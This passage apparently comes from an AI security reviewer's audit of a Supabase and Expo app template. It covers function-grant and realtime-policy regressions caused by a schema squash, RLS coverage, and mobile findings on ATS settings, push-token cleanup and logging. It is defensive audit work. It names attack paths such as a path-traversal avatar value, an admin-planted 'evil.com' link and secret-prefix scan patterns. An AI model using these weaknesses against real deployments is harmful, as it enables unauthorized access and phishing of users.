| realtime:messages:select_policies_lost_in_squash | P0 (regression) | Realtime ACL | `supabase/migrations/20260519195650_squashed_baseline.sql` (nothing emitted for `realtime.messages` policies) | Live probe `SELECT * FROM pg_policies WHERE schemaname='realtime' AND tablename='messages'` returns 0 rows. RLS is enabled on `realtime.messages` but with ZERO SELECT policies; subscribers fail closed (no events received). Iter-7 / iter-8 audit certified two policies present: "Admin realtime topics" (admin-scoped) and "Profile topic owner only" (user-scoped). Migration `20260515225949_realtime_admin_topics_acl.sql` (referenced by iter-8 baseline as the May 15 hardening) was squashed but the `realtime.messages` policies were NOT preserved by pg_dump (which by default skips policies in non-public schemas). Six SECURITY DEFINER broadcast triggers (`broadcast_admin_users_change`, `broadcast_app_settings_change`, `broadcast_audit_log_insert`, `broadcast_legal_pages_change`, `broadcast_profile_change`) call `realtime.send(..., 'topic', true)` with `private=true`; without the matching SELECT policy on `realtime.messages`, NO authenticated client receives any of these broadcasts. Per standard `~/.claude/agent-os/standards/supabase/realtime-broadcast-hardening.md`: "A private send without the SELECT policy yields silent zero-event subscriptions (security gap hidden as a UI bug)." Functional impact today: all 5 admin realtime features (admin user list refresh, audit log live append, app settings sync, legal pages live update, profile across-tab sync) are silently broken on a fresh `db reset`. Security impact: a fork developer encountering "realtime not working" is likely to "fix" the UX by either flipping `private=false` (broadcasts publicly to any subscriber on the topic) or creating an overly-permissive SELECT policy. Both fail open. This is a textbook example of a security gap manifesting as a UI bug, which is the most expensive class to debug. Same fix path as above: post-squash hardening migration OR --no-acl wrapper that re-emits the cross-schema policies. | Open | -- |
| rls:profiles:app_role_visible_to_org_members | P3 | RLS / Information disclosure | `supabase/migrations/20260519195650_squashed_baseline.sql:3796` (`profiles_select` policy) + `profiles` table columns 3128 (`app_role`) | The `profiles_select` policy allows any authenticated user to see all rows in their organization (`organization_id = get_my_organization_id()`). Since PostgREST returns ALL columns by default, every org member can see every other member's `app_role` ("admin" vs "standard"). This is a soft information disclosure: a low-privilege org member can enumerate which org colleagues are global app admins (`app_role = 'admin'`). Not immediately exploitable (the attacker would already have valid auth and visibility into the org), but it accelerates targeted social engineering and credential phishing against known admins. Two mitigation paths: (a) add a column-level grant exclusion: `REVOKE SELECT (app_role) FROM authenticated; GRANT SELECT (id, email, first_name, last_name, organization_id, org_role, ...) TO authenticated;` (Postgres column-level permissions interact with RLS correctly), OR (b) channel profile reads through `get_my_profile()` + `get_organization_members()` RPCs (which already exist) and remove the broad `profiles_select` row policy. Lower-leverage now; the cost goes up the moment forks add fields like `phone_number`, `salary_band`, `permissions` to profiles. | Open | -- |
| rls:user_consents:select_policy_role_inconsistent | P3 | RLS / Defense-in-depth | `supabase/migrations/20260519195650_squashed_baseline.sql:3863` (`users_read_own_consents` policy) | The `users_read_own_consents` SELECT policy is the only one in the schema with role `{public}` (every other policy uses `{authenticated}` or explicit `{anon,authenticated}`). The `USING (auth.uid() = user_id)` clause fails closed for anon (returns NULL), so this is NOT exploitable today. But the inconsistency is a fork-trap: a maintainer copying this policy as a template for a new user-data table may forget to constrain the role, and the next iteration may add a SELECT policy without the `auth.uid() IS NOT NULL` implicit guard. The fix is one line: `FOR SELECT TO authenticated USING (...)`. Add it during the next squash hardening pass alongside the P0 fixes. | Open | -- |

### RLS coverage matrix (live verified)

| Table | RLS | FORCE | SELECT | INSERT | UPDATE | DELETE | Writes via |
|---|---|---|---|---|---|---|---|
| analytics_events | yes | yes | admin | -- | -- | -- | `log_analytics_event` SDef |
| app_settings | yes | yes | admin + public-flag | admin | admin | -- | RPC + RLS |
| audit_logs | yes | yes | admin | -- | -- | -- | `log_audit_event` SDef |
| email_logs | yes | yes | admin | -- | -- | -- | `log_email` SDef |
| integration_logs | yes | yes | admin | -- | -- | -- | `log_integration_event` SDef |
| legal_pages | yes | no (intentional, ADR-0092) | published | -- | -- | -- | `upsert_legal_page` SDef |
| notifications | yes | yes | own + admin | -- | own | -- | `create_notification`/`bulk_insert_notifications` SDef |
| organizations | yes | yes | own org | -- | own org admin | -- | RLS + SDef |
| profiles | yes | yes | own + org | -- | own + protect_profile_fields | -- | RLS + SDef |
| push_tokens | yes | yes | own | own | own | own | RLS + RPC |
| system_logs | yes | yes | admin | -- | -- | -- | `log_event` SDef |
| user_activity | yes | no (intentional, ADR-0092) | admin | -- | -- | -- | `touch_user_activity` SDef |
| user_consents | yes | yes | own (role:public, fails closed for anon) | own | -- | -- | RLS |
| user_files | yes | yes | own | own | own | own | RLS + SDef |

### SECURITY DEFINER inventory (50 functions, search_path verified clean)

All 50 SECURITY DEFINER functions in `public` have explicit `SET search_path` (verified live via `pg_proc.proconfig`). Grants summary:

- **Correctly locked to service_role (3):** `create_notification`, `get_push_tokens_for_users` (REVOKE FROM PUBLIC + GRANT to service_role only; verified live).
- **Broadly granted to authenticated/anon (47):** the remaining 47 functions including the 8 internal-only ones flagged as P0 above. The 39 NOT flagged use the inline `auth.uid()` check inside the function body to gate per-row authorization (e.g., `update_my_profile`, `get_my_profile`, `confirm_user_file`), which is the correct pattern. The 8 flagged are the ones that should be `service_role` only per the audit-log-rpc standard.

### Re-audit of iter-7/8 baseline (Database scope only)

All P0/P1 items closed in iter-7/8 within the Database scope remain RESOLVED at the SECURITY DEFINER body / SQL level, EXCEPT for the two grant/policy regressions above that were undone by the squash:

| Prior item | Verification | Status |
|---|---|---|
| `protect_profile_fields` per-column allowlist | Function body lines 1980-2068 confirms per-column gate via `app.bypass_columns` GUC; 11 protected columns enumerated | Resolved (body) |
| `update_user_app_role` self-change + last-admin guard | Lines 2728-2736 confirm both guards; narrow bypass `app_role` only; GUC cleared in success + error paths | Resolved |
| `is_last_active_admin` TOCTOU race | Lines 1696-1700 confirm `FOR UPDATE` lock on active admins before counting | Resolved |
| `assert_internal_role` defense-in-depth gate | Lines 183-205 confirm positive allowlist; fails closed on NULL | Resolved |
| `upsert_legal_page` p_actor_id gate | Lines 2847-2850 confirm only service_role can pass explicit `p_actor_id` | Resolved |
| `auto_create_profile` sanitization | Lines 224-227 confirm name trim + 85-char cap | Resolved |
| FORCE ROW LEVEL SECURITY coverage | 12/14 public tables forced; `legal_pages` + `user_activity` intentional per ADR-0092 | Resolved (ADR-0092) |
| SECURITY DEFINER functions with `SET search_path` | Live probe confirms ALL 50 functions have explicit search_path | Resolved |
| Tables in public without RLS | Live probe: 0 matches | Resolved |
| Tables with RLS enabled and no policies in public | Live probe: 0 matches (realtime.messages is in `realtime` schema; broken -- see P0 #2) | Resolved (public scope) |
| Money columns / fintech | No money columns in this template iteration; no fintech tables yet | N/A -- re-confirmed scope |
| `get_push_tokens_for_users` service_role only | Body resolved; grant ACL regressed to anon/authenticated (see P0 #1); inline gate still blocks | Mixed (body resolved, grants regressed) |
| `set_audit_user` trigger preserves created_by | Lines 2226-2228 confirm COALESCE pattern | Resolved |

### Squash regression mechanic (rootcause analysis)

The squash on 2026-05-19 used `supabase db dump` (per ADR-0095, `supabase-db-dump-gotchas.md`) which delegates to `pg_dump --schema public`. The `pg_dump --schema=public` mode:

1. EMITS `REVOKE ALL ON FUNCTION ... FROM PUBLIC` + `GRANT ALL ON FUNCTION ... TO anon/authenticated/service_role` for every public function, regardless of the prior REVOKE state. This is pg_dump's deterministic re-emit; it does not preserve the intentional REVOKEs from `anon`/`authenticated` because those are not the default state in pg_dump's mental model.
2. SKIPS policies on tables outside the dumped schema. `realtime.messages` policies (in the `realtime` schema, owned by `supabase_realtime_admin`) are NOT emitted by `--schema public`.

This is documented in memory `supabase-db-dump-gotchas.md` and ADR-0095, but the implications for the two-layer security model were not anticipated. The squash effectively replaced a two-layer defense (REVOKE + inline role-gate; SEND private + RLS policy) with a one-layer defense (inline role-gate only; SEND private only). One layer is sufficient TODAY for the existing functions, but the template ships with a broken contract for future forks.

### Checklist results (Database scope)

| Check | Status |
|---|---|
| RLS enabled on every user-data table | PASS (14/14 public tables) |
| INSERT/UPDATE policy parity (privilege escalation guard) | PASS (no INSERT policy in scope has a business-logic condition that's absent from UPDATE; admin/owner writes go through SECURITY DEFINER) |
| SECURITY DEFINER + SET search_path | PASS (50/50 functions; live probe clean) |
| SECURITY DEFINER + REVOKE FROM PUBLIC, anon, authenticated | **FAIL** (8 internal-only functions have anon/authenticated EXECUTE -- see P0 #1) |
| Trigger functions SECURITY DEFINER with safe search_path | PASS (`broadcast_*` triggers use `search_path = ''`; SQL inside is fully qualified) |
| Money columns NOT float | N/A (no money columns) |
| Append-only log tables (no UPDATE/DELETE policies) | PASS (audit_logs, email_logs, system_logs, integration_logs, analytics_events, user_consents all have only SELECT policy + writes via SECURITY DEFINER) |
| Soft delete on user-data tables | PASS (`deleted_at` + `deleted_by` on app_settings, legal_pages, organizations, profiles, user_files; excluded by RPC USING clauses) |
| Audit fields present (created_at/updated_at/created_by/updated_by) | PASS on all mutable tables except `user_activity` (intentional per its comment) |
| FORCE ROW LEVEL SECURITY on sensitive tables | PASS (12/14; intentional exclusions per ADR-0092) |
| Realtime broadcast `private=true` + matching SELECT policy on realtime.messages | **FAIL** (private=true: PASS for all 6 broadcasts; SELECT policy: 0 present -- see P0 #2) |
| Destructive migrations without authorization | N/A (single squash baseline migration; no DROP TABLE / DROP COLUMN / TRUNCATE) |
| Functions accepting user input use parameterized SQL (no string-concat EXECUTE) | PASS (no `EXECUTE format(...)` with `%s` against user input; all dynamic ORDER BY in `get_admin_users` uses whitelist CASE) |
| Helper functions (is_admin, is_org_admin) use `(SELECT auth.uid())` for cache | PASS (both wrap `auth.uid()` in subselect per `rls-pragmatic.md` performance rule) |
| Foreign keys on user_id reference auth.users with appropriate cascade | PASS (CASCADE on rows that lose meaning without user; SET NULL on audit/log fields) |
| Indexes on RLS-referenced columns | PASS (profiles.organization_id, push_tokens.user_id, user_files.user_id all indexed) |
| Trigger fires only on intended events | PASS (UPDATE OF column-scoped where appropriate) |
| Function error handling (EXCEPTION blocks for FOR UPDATE locks etc.) | PASS (`update_member_role`, `update_user_app_role`, `admin_update_user_profile` clear GUC bypass + raise on FOR UPDATE miss; transaction rollback covers the rest) |
| Idempotency on financial RPCs | N/A (no financial RPCs); `confirm_user_file` is idempotent on `(entity_type, entity_id)` |

### Storage policies note (`storage.objects`)

12 storage policies across 4 buckets (app-assets, avatars, files, temp). Symmetric squash regression class: the `avatars` bucket has 4 policies (`User can ... own avatar` + `Authenticated users can view avatars`) without `TO authenticated`, defaulting to PUBLIC role. Per iter-8 follow-up commit `5f3fc42`, these were hardened with `TO authenticated`; the squashed baseline emitted the original DEFAULT-PUBLIC versions. Non-exploitable today (USING clauses require `auth.uid() = folder[1]` which fails for anon), but symmetric with the function-grant regression. Folded into the P0 #1 fix scope (same migration that re-applies REVOKEs to functions should re-apply `TO authenticated` to these policies).

### Positive observations (Database)

- ALL 50 SECURITY DEFINER functions have explicit `SET search_path` -- clean against the schema-hijack class.
- `protect_profile_fields` per-column allowlist is the right design: 11 sensitive columns explicitly enumerated, each requires opt-in in the calling RPC.
- `is_last_active_admin` correctly uses `FOR UPDATE` to defeat the TOCTOU race when demoting an admin.
- `upsert_legal_page` defense-in-depth: only `auth.role() = 'service_role'` can pass an explicit `p_actor_id`. Authenticated callers MUST fall back to JWT identity.
- `confirm_user_file` is idempotent + conflict-aware: same entity returns `was_idempotent=true`; different entity returns 40001 / 409.
- `is_admin()`, `is_org_admin()` both wrap `auth.uid()` in `(SELECT auth.uid())` for per-query caching per `rls-pragmatic.md` performance rule.
- `update_user_app_role` and `update_member_role` both wrap their GUC bypass + UPDATE pair so the transaction rollback clears the bypass on any exception path.
- The seed.sql `SET session_replication_role = 'replica'` correctly bypasses triggers during bulk fixture load.
- 14/14 public tables have RLS enabled. No fail-open tables.
- No `EXECUTE format(...)` against user input; no dynamic-SQL injection vector.
- Trigger `broadcast_admin_users_change` uses `UPDATE OF app_role, is_active, deactivated_at, first_name, last_name, avatar_url, email` (column-scoped) -- does not fire on every `updated_at` change.
- `packages/db/src/errors.ts` USER_FACING_MESSAGES allowlist (lines 79-83) is exemplary defense-in-depth. ZodError is special-cased to never echo user input (line 144-152). `reportError` swallows reporter throws so observability bugs don't replace real error messages (lines 27-31).

### Standard improvement opportunity

[standard-radar: nice-to-have] `~/.claude/agent-os/standards/supabase/audit-log-rpc.md` documents the REVOKE-FROM-PUBLIC rule for the function-creation side, but does not mention the squash regression class. Memory `supabase-db-dump-gotchas.md` documents pg_dump behavior but does not mention the security implications for the two-layer model.

Proposed addition (one paragraph to `audit-log-rpc.md`, under a new "Squash safety" subsection): "When a squash is performed via `supabase db dump` (pg_dump under the hood), the intentional REVOKEs documented above are NOT preserved -- pg_dump re-emits its default `GRANT ALL ... TO anon, authenticated, service_role` pattern. After every squash, append a hardening migration that re-applies all REVOKEs declared in this standard. Alternatively, wrap `supabase db dump` in a filter that strips matching GRANT lines. Same applies to `realtime.messages` policies, which pg_dump in `--schema=public` mode does not emit."

Wait for human authorization before editing the standard.

### Verdict

**Request Changes.** The two P0 squash regressions reverse hardening that earlier audits confirmed. Both are non-exploitable TODAY because the second layer (inline runtime gate; `private=true` on send) holds, but the template ships a broken security contract to every fork. The fix is mechanical:

1. Add a new migration (timestamp after `20260519195650_squashed_baseline.sql`) that re-applies: (a) `REVOKE EXECUTE ... FROM anon, authenticated` on the 8 affected functions, (b) the two `realtime.messages` SELECT policies, (c) `TO authenticated` clause on the 4 avatar storage policies.
2. Document a squash post-step in `scripts/squash-to-main.sh` (or wherever squash lives): "After `supabase db dump`, append the manual hardening file" -- OR -- pipe pg_dump output through a sed/perl filter that drops the default grant emits for the function names on a deny-list.

The 2 P3 items (profiles.app_role visibility, user_consents role inconsistency) are template polish; bundle with the next squash hardening pass.

No findings re-flag closed iter-7/8 items at the SQL level. The regressions are squash artifacts, NOT new code drift.

---

## Iter-9 results: Domain 6 Mobile Security (React Native / Expo) (2026-05-22)

Scope: `apps/mobile/**` recursively + mobile-consumed shared layer (`packages/db/src/client.native.ts`, `packages/storage/src/avatar.native.ts`, `packages/hooks/src/use-realtime-channel.ts`, mobile validators in `packages/validators/`). Reviewer: security-reviewer (opus). Baseline: iter-8 (1 mobile pre-existing finding now Fixed; verified in Domain 1 review).

Final tally: **P0=0, P1=0, P2=1 new (deferred), P3=2 new, Nit=2 new**. The mobile attack surface is small and well-defended: tokens in expo-secure-store (not AsyncStorage), no service_role exposure, deep-link allowlist hardened against unicode/encoding tricks, role gate is server-RLS-first with client-side UI shielding only. The new findings are mostly fork-time traps (NSAllowsLocalNetworking, push token cleanup absent on sign-out) plus a DX gap in mobile error visibility. No release blockers. Approve.

| ID | Severity | Domain | File:Line | Description | Status | Fixed In |
|----|----------|--------|-----------|-------------|--------|----------|
| mobile:app.json:ats_allows_local_networking_unconditional | P2 should-fix | iOS ATS / Production safety | `apps/mobile/app.json:15-19` | `expo.ios.infoPlist.NSAppTransportSecurity.NSAllowsLocalNetworking = true` is set unconditionally. The flag is required so dev builds can reach `http://127.0.0.1:54321` Supabase local. But it ships to production EAS builds too: any HTTP traffic over `.local`, `127.0.0.1`, or `localhost` will bypass App Transport Security in production. Apple no longer requires extra entitlements for this flag, but in production an attacker on the same wifi can set up a local responder for `myproject.local` and any feature that resolves that host (mDNS / Bonjour discovery / future dev-only debug tools shipped accidentally) will accept cleartext. Pareto template ships without any feature that needs this in production, so the impact today is bounded. BUT: forks that copy `app.json` verbatim and add a feature that talks to a local network device (e.g., IoT companion app, Chromecast discovery, AirPlay) will inherit the bypass. Fix: split the `infoPlist` between `app.json` (production: drop `NSAllowsLocalNetworking`) and `app.config.ts` (dev override via `process.env.EXPO_PUBLIC_DEV === '1'` or by reading `EAS_BUILD_PROFILE`). OR document as intentional in a comment with the fork checklist gate ("if shipping production, remove this line"). Currently no comment, no doc, no fork-checklist mention. | Open | -- |
| mobile:auth-context.tsx:push_token_not_cleared_on_signout | P3 should-fix (functional security) | Push notifications / Session hygiene | `apps/mobile/src/lib/auth-context.tsx:101-107` (signOut) + `apps/mobile/src/lib/notifications/register.ts:158-234` (usePushRegistration) + `supabase/migrations/20260519195650_squashed_baseline.sql:2165-2211` (register_push_token RPC — no `delete_my_push_token` RPC exists) | The mobile sign-out path calls `supabase.auth.signOut()` but does NOT delete the push token row for the signing-out user from `public.push_tokens`. The row is owned by the user (RLS policy allows own-row DELETE per the squashed baseline) so cleanup is possible client-side, but no code performs it. Consequence: user A signs out, gives the device to user B (or factory reset doesn't happen), and the Expo push token row still maps to user A's id in the DB. Any future `send-push` Edge Function call targeting user A reaches user B's device (until user B signs in and `register_push_token` upserts, which triggers the prune-to-10 LRU; older orphans linger for users who never re-sign-in). For a forkable template, shared devices (kiosks, family Android tablets, kids switching accounts) are a real scenario and the leak is silent — no UI signal that user A's notifications are landing on user B's lock screen. Fix: in `signOut()` (auth-context.tsx) BEFORE calling `supabase.auth.signOut()`, delete the current device's row: `await supabase.from('push_tokens').delete().eq('device_id', deviceId).eq('user_id', currentUserId)` where `deviceId` is read from secure storage (same `pareto.push.device_id` key) and `currentUserId` is from `session.user.id`. Errors are non-blocking (log + continue). The reverse order (signOut first, then delete) would fail RLS because the session is gone. Alternative: a `delete_my_device_push_token` RPC keyed by device_id. The template ships a forked-default "we sometimes send notifications to wrong users" behavior. | Open | -- |
| mobile:observability:console_error_in_prod | P3 nit | Mobile observability / Information leakage | `apps/mobile/src/lib/observability/index.ts:20` + `apps/mobile/src/lib/env.ts:22` | `reportError` ships `console.error("[pareto/mobile] error", {...})` unconditionally — there is no `__DEV__` gate. In a production Expo build, every reported error (auth failures, storage failures, SecureStore corruption, OAuth provider errors, push registration errors) writes to the JavaScript console which surfaces in Xcode/Logcat. App Store/Play Store reviewers and anyone using `adb logcat` / Xcode device logs against an installed production build can read the error stream. Not direct token leakage (`reportError` callers do not pass tokens), but error messages can include user emails (passed by callers in `context`), Supabase URLs, and stack traces. Same applies to `env.ts:22` `console.error("Missing or invalid environment variables...")` which prints the env field error map on startup if EXPO_PUBLIC_* is misconfigured (low risk: only env names, no values). Fix: gate `console.*` calls behind `if (__DEV__)` in `observability/index.ts`. When the real backend (`posthog-react-native` / Sentry) wires in Phase 6, the in-memory transport will replace this and the gate becomes redundant — but it's needed today. Mirrors the `__DEV__` gate already in place at `register.ts:62`. | Open | -- |
| mobile:legal-renderer:linking_openurl_no_confirm_for_external | Nit | Deep links / Phishing | `apps/mobile/src/components/legal-html-renderer.tsx:182-186` (safeOpen) | `safeOpen(href)` validates scheme against `^(https?:|mailto:)` and then calls `Linking.openURL(href)` directly. Legal pages (Terms of Service, Privacy Policy) are admin-authored content, so the threat is low: the upstream sanitizer (`sanitizeLegalPageHtml` in apps/web) and the parse-time scheme check in this renderer (line 117) bound what URLs can land here. BUT: a compromised admin account (insider threat or admin credential takeover) can push an arbitrary `https://evil.com` link into a legal page, and this code opens it with no UI confirmation. Defense-in-depth would: (a) require user confirmation before opening external URLs (Alert with "Open external link?" + href domain visible), OR (b) restrict legal-page external links to a project-owned domain allowlist (matching `EXPO_PUBLIC_SUPABASE_URL` host + project URL). The current implementation is functionally correct against today's threat model; the nit flags the missing defense-in-depth layer that pays off the moment a fork adds user-generated content paths through this renderer (common for help/about pages, knowledge base). | Open | -- |
| mobile:resolve-avatar:url_path_unsanitized | Nit | Open redirect / SSRF surface | `apps/mobile/src/lib/storage/resolve-avatar-url.ts:14-18` | `resolveAvatarUrl(path)` constructs `${env.EXPO_PUBLIC_SUPABASE_URL}/storage/v1/object/public/avatars/${path}` after only checking `path.includes("://")`. A profile row whose `avatar_url` value was set to `"../private-bucket/some-file"` (path traversal) or to a host-relative absolute path would slip past. Today the column is server-controlled (only `update_my_profile` RPC writes it, and the value comes from the upload result), and `://` detection routes absolute URLs through unchanged — so this is not exploitable. Defensive hardening: reject any `path` containing `..`, `\`, `?`, `#`, or control chars before concatenating. Same risk class as the deep-link allowlist (which IS hardened). For a forkable template, the hardening costs 3 lines and removes a class of "I added a new column whose value flows here" fork-time mistakes. | Open | -- |

### Secure storage audit (where each piece of state lives)

| Data | Storage | Justified? |
|---|---|---|
| Supabase session (access_token, refresh_token) | `expo-secure-store` via `ExpoSecureStoreAdapter` (`packages/db/src/client.native.ts:16-39`) | Yes (Keychain on iOS, EncryptedSharedPreferences on Android). Correct per `mobile-auth-flow.md`. |
| `pareto.push.device_id` (per-install UUID) | `expo-secure-store` (`register.ts:33,37,40`) | Yes (low-sensitivity but stays consistent with the security baseline). |
| TanStack Query cache | `@react-native-async-storage/async-storage` (`query-client.ts:21,64,67,72`) | Yes for the data shape: only `STABLE`/`STATIC` tier queries persist; `auth.*` queries excluded explicitly (`query-client.ts:91-95`). No tokens or session data in this cache. |
| PKCE verifier | supabase-js internal (managed by SDK via `storage: ExpoSecureStoreAdapter`) | Yes (verifier inherits the SecureStore adapter; no manual handling). |
| EXPO_PUBLIC_* env vars | Bundled into JS (Expo runtime) | Yes for `SUPABASE_URL` + `SUPABASE_PUBLISHABLE_KEY` (publishable/anon, designed for client exposure). NO service_role / no webhook secret found. |

**No `AsyncStorage` use for auth tokens. No `localStorage` use anywhere (mobile-auth-pattern rule enforced).** The two persistence layers are correctly tiered: secure-store for secrets, async-storage for query cache.

### Deep link / URL handlers inventory

| Handler | File | Validation |
|---|---|---|
| OAuth callback URL parsing | `apps/mobile/src/lib/auth/oauth.ts:73,77-90` | Parses `Linking.parse(result.url)` query params + URL fragment for `code` only. PKCE verifier owned by supabase-js (no manual challenge generation; comment at line 6-8 explains why). |
| Password reset deep link (`pareto://update-password`) | `apps/mobile/src/app/(auth)/update-password.tsx:51-66` | EXCLUSIVE reliance on `PASSWORD_RECOVERY` auth event (line 53). Prior implementation fell back to `getSession()` and was vulnerable to shared-device takeover (line 44-50 comment). Explicitly fixed; correct. |
| Push notification deep link | `apps/mobile/src/app/(app)/_layout.tsx:79-88` + `apps/mobile/src/lib/notifications/route-allowlist.ts:19-67` | Hardened allowlist: rejects external schemes, protocol-relative URLs, query strings, fragments, backslash, control chars (`\x00-\x1f\x7f  ​`), path traversal (literal + percent-encoded + double-encoded), exact-prefix matching with trailing-slash guard. Excludes `/(app)/admin` explicitly. Exemplary. |
| Legal page link clicks | `apps/mobile/src/components/legal-html-renderer.tsx:43,117,182-186` | Scheme allowlist `^(https?:|mailto:)` at parse time AND at click time. No UI confirmation before open (see Nit finding above). |
| Custom URL scheme | `apps/mobile/app.json:8` (`scheme: "pareto"`) | OAuth deep link target. Per fork-checklist-mobile.md, MUST be renamed before shipping. The `<FILL_IN>` placeholders for `owner` and `extra.eas.projectId` are explicit; `scheme` is NOT marked as a placeholder (a fork copying the file may forget). |

### Permissions audit (app.json + native modules)

App.json declares ZERO explicit permissions blocks. Runtime permissions requested by code:

| Permission | Requested at | Justified? |
|---|---|---|
| Push notifications (iOS + Android) | `Notifications.requestPermissionsAsync()` (`register.ts:89`) | Yes (notification feature). Gated behind `Device.isDevice` check. |
| Media library / Photos | `ImagePicker.requestMediaLibraryPermissionsAsync()` (`avatar.native.ts:56`) | Yes (avatar upload feature). |
| Camera, Contacts, Location, Microphone, Health, Calendar, Reminders, Bluetooth | NOT REQUESTED | Correct (no feature needs them). |

**No iOS `infoPlist` privacy usage strings populated** (`NSPhotoLibraryUsageDescription`, `NSCameraUsageDescription`, etc.). Apple requires these strings when the app requests the permission, OR the app crashes on first permission prompt. `expo-image-picker` ships default placeholder strings; if a fork removes the plugin or upgrades it, the string requirement may shift. Forks adding new permissions (camera for profile photo capture, contacts for invite friends, location for proximity features) MUST add the strings or face App Store rejection. The fork-checklist-mobile.md mentions identifiers + brand color but does NOT mention `infoPlist` privacy strings. (Documentation gap, not a vulnerability.)

### EAS config (eas.json) — release readiness

| Profile | Status | Notes |
|---|---|---|
| `development` | `developmentClient: true`, internal distribution, iOS simulator allowed | OK for dev. |
| `preview` | `distribution: "internal"` only | Stub. No code signing, no `env` block. |
| `production` | `{}` empty | Stub. No code signing, no resource class, no `env`, no app version source declaration. Forks WILL hit an EAS build failure at first `eas build --profile production` and need to add `credentialsSource`, `env`, `releaseChannel`, etc. This is intentional template scaffolding (matches `<FILL_IN>` style in app.json), BUT no comment or fork-checklist line points at this. |

### Checklist results (Mobile scope)

| Check | Status |
|---|---|
| Auth tokens in expo-secure-store (NOT AsyncStorage) | PASS (`client.native.ts:16-39`) |
| EXPO_PUBLIC_SUPABASE_SERVICE_ROLE_KEY exposed | PASS (zero matches in mobile source for `SERVICE_ROLE`, `whsec_`, `sk_`, `pk_live`) |
| Deep link handling accepts auth tokens from untrusted sources | PASS (OAuth callback owned by `expo-web-browser` + supabase-js PKCE; password recovery via `PASSWORD_RECOVERY` event only) |
| Biometric auth bypass | N/A (no biometric auth implemented; no `expo-local-authentication` in deps) |
| Vendor placeholder values in app.json (bundleIdentifier, package name, owner) | DOCUMENTED PLACEHOLDERS: `expo.owner: "<FILL_IN>"` + `extra.eas.projectId: "<FILL_IN>"` + `_fork_checklist` string at line 57. `bundleIdentifier` and `package` are NOT marked as placeholders (set to `com.pareto.mobile`). `fork-checklist-mobile.md:78-79` EXPLICITLY says "Never ship with com.pareto.mobile as bundle identifier: App Store will reject it" — the rule is documented but the JSON itself uses live values, not `<FILL_IN>`. A fork that copies and skips the doc will hit App Store rejection. Acceptable for a template (the `_fork_checklist` string in `extra` IS a reasonable in-place reminder). |
| Realtime channels handle TOKEN_REFRESHED + SIGNED_OUT | PASS (`packages/hooks/src/use-realtime-channel.ts:96-110` handles both events; mobile-consumed hooks: useAdminUsers, useLegalPages, useNotificationFlags, useAppSettings, useAdminAuditLogs, useNotifications, useRealtimeProfile all wired through it) |
| Client-side entitlement checking (RevenueCat) | N/A (no RevenueCat in deps) |
| Certificate pinning for production | NOT IMPLEMENTED (acceptable for template; no fintech in scope) |
| Push token not cleared on sign-out | **FAIL** (see P3 finding above) |
| External URLs validated before Linking.openURL / WebView | PARTIAL (scheme allowlist present; user-confirmation defense-in-depth absent — see Nit) |
| Error messages leaking internal state to mobile logs | PARTIAL (production builds expose `console.error` from `observability/index.ts` — see P3 nit) |
| expo-secure-store keys namespaced (collision across forks on same device) | PARTIAL (`pareto.push.device_id` is namespaced; supabase-js default storage key is `sb-{project_ref}-auth-token` which is project-ref-scoped, NOT app-bundle-scoped — different forks with different Supabase projects collide-free, but two forks pointing at the same Supabase project on the same device would share the auth token. Edge case; not flagged.) |
| Background app state clears sensitive data from memory | N/A (no in-memory secrets to clear; tokens are managed by supabase-js + SecureStore) |
| Screenshot / screen recording disabled for sensitive screens | NOT IMPLEMENTED (acceptable for template; no fintech / no PII screens beyond profile name+email). Forks with payment cards, OTP, or PII screens MUST add `FLAG_SECURE` (Android) + iOS screenshot detection. |
| Network security config / ATS hardening | **FAIL** — `NSAllowsLocalNetworking: true` ships unconditionally (see P2 finding above) |
| Over-privileged permissions in app.json | PASS (zero permissions in app.json; permissions requested at runtime only when needed) |
| Console.log with auth state in production code paths | PARTIAL (see P3 nit; no token/password in logs, but emails + stack traces flow through observability shim) |
| Loading states on auth transitions (race condition UX) | PASS (`_layout.tsx:77` returns null while loading; AuthGate guards segments + isLoading; OAuth callback skip-guard fixed in iter-9 Domain 1 audit) |
| Env vars validated at app start | PASS (`apps/mobile/src/lib/env.ts:14-27` Zod safeParse + fail-fast; side-effect imported in `_layout.tsx:20` before any other code) |
| app.json: placeholder values clearly marked | PARTIAL (owner + projectId marked `<FILL_IN>`; bundleIdentifier + package NOT marked; relies on `_fork_checklist` string + external doc) |
| EAS production profile configured | NOT (empty `production: {}`; intentional stub — see EAS config table above) |
| iOS infoPlist privacy strings populated | NOT (no privacy strings; expo-image-picker plugin ships defaults; forks adding new permissions WILL hit this) |
| fork-checklist-mobile.md exists | PASS (`agent-os/standards/frontend/fork-checklist-mobile.md` — read and matches template state) |

### Re-audit of iter-7/8 mobile baseline

All P3 mobile items closed in iter-7/8 within the Mobile scope remain RESOLVED, with the addition of the OAuth callback skip-guard fix:

| Prior item | Verification | Status |
|---|---|---|
| `mobile:auth-gate:segments_tuple_oauth_callback_skip_broken` (pre-existing iter-8) | `_layout.tsx:53,63` widened to `readonly string[]` + `segments[segments.length - 1]` check; verified by Domain 1 agent earlier this session | Fixed |
| `mobile:errorReporter:swap_point_unwired` (iter-8) | `setErrorReporter(reportError)` wired at module level (`_layout.tsx:33`) | Resolved |
| `mobile:client.native:console_error_logs` (iter-7) | All 3 `console.error` replaced with `reportError` from `@pareto/db/errors`; default shim still console-backed (see P3 nit in this audit) | Resolved (per iter-7 scope) |
| `mobile:avatar:bypasses_edge_function` (iter-7 → DEBT-014 closed 2026-05-19) | `apps/mobile/src/lib/storage/avatar.native.ts:20,102` now calls `uploadAvatar` from `@pareto/storage`; the shared adapter (`packages/storage/src/avatar.native.ts`) handles auth + retry + timeout + REST upload. Direct REST call is preserved INSIDE the shared package (RN/Hermes constraint) but mobile no longer has the inline fetch. | Resolved |
| Mobile auth pattern compliance | `client.native.ts` uses `expo-secure-store` + `flowType: 'pkce'`; no `@supabase/ssr`, no `next/headers`, no `'use server'` in mobile source; `onAuthStateChange` callbacks all sync per `auth-listener-sync-only` | Resolved |
| Realtime mobile-consumed channels TOKEN_REFRESHED + SIGNED_OUT | `useRealtimeChannel` handles both; `useRealtimeProfile` handles both; `useNotifications` handles both | Resolved |
| Module-load `createClient()` for sign-up screen | `sign-up.tsx:51` constructs lazily; other auth screens (login, update-password, forgot-password, auth-context, oauth) still construct at module load — see iter-9 Domain 1 P3 finding `auth:auth-context.tsx:module_load_supabase_client` (not re-flagged here, already tracked) | Tracked (Domain 1) |

### Positive observations (Mobile)

- Auth tokens in `expo-secure-store` via a dedicated adapter that wraps every operation in a try/catch and routes errors through `reportError`. No silent failure on a corrupt keychain.
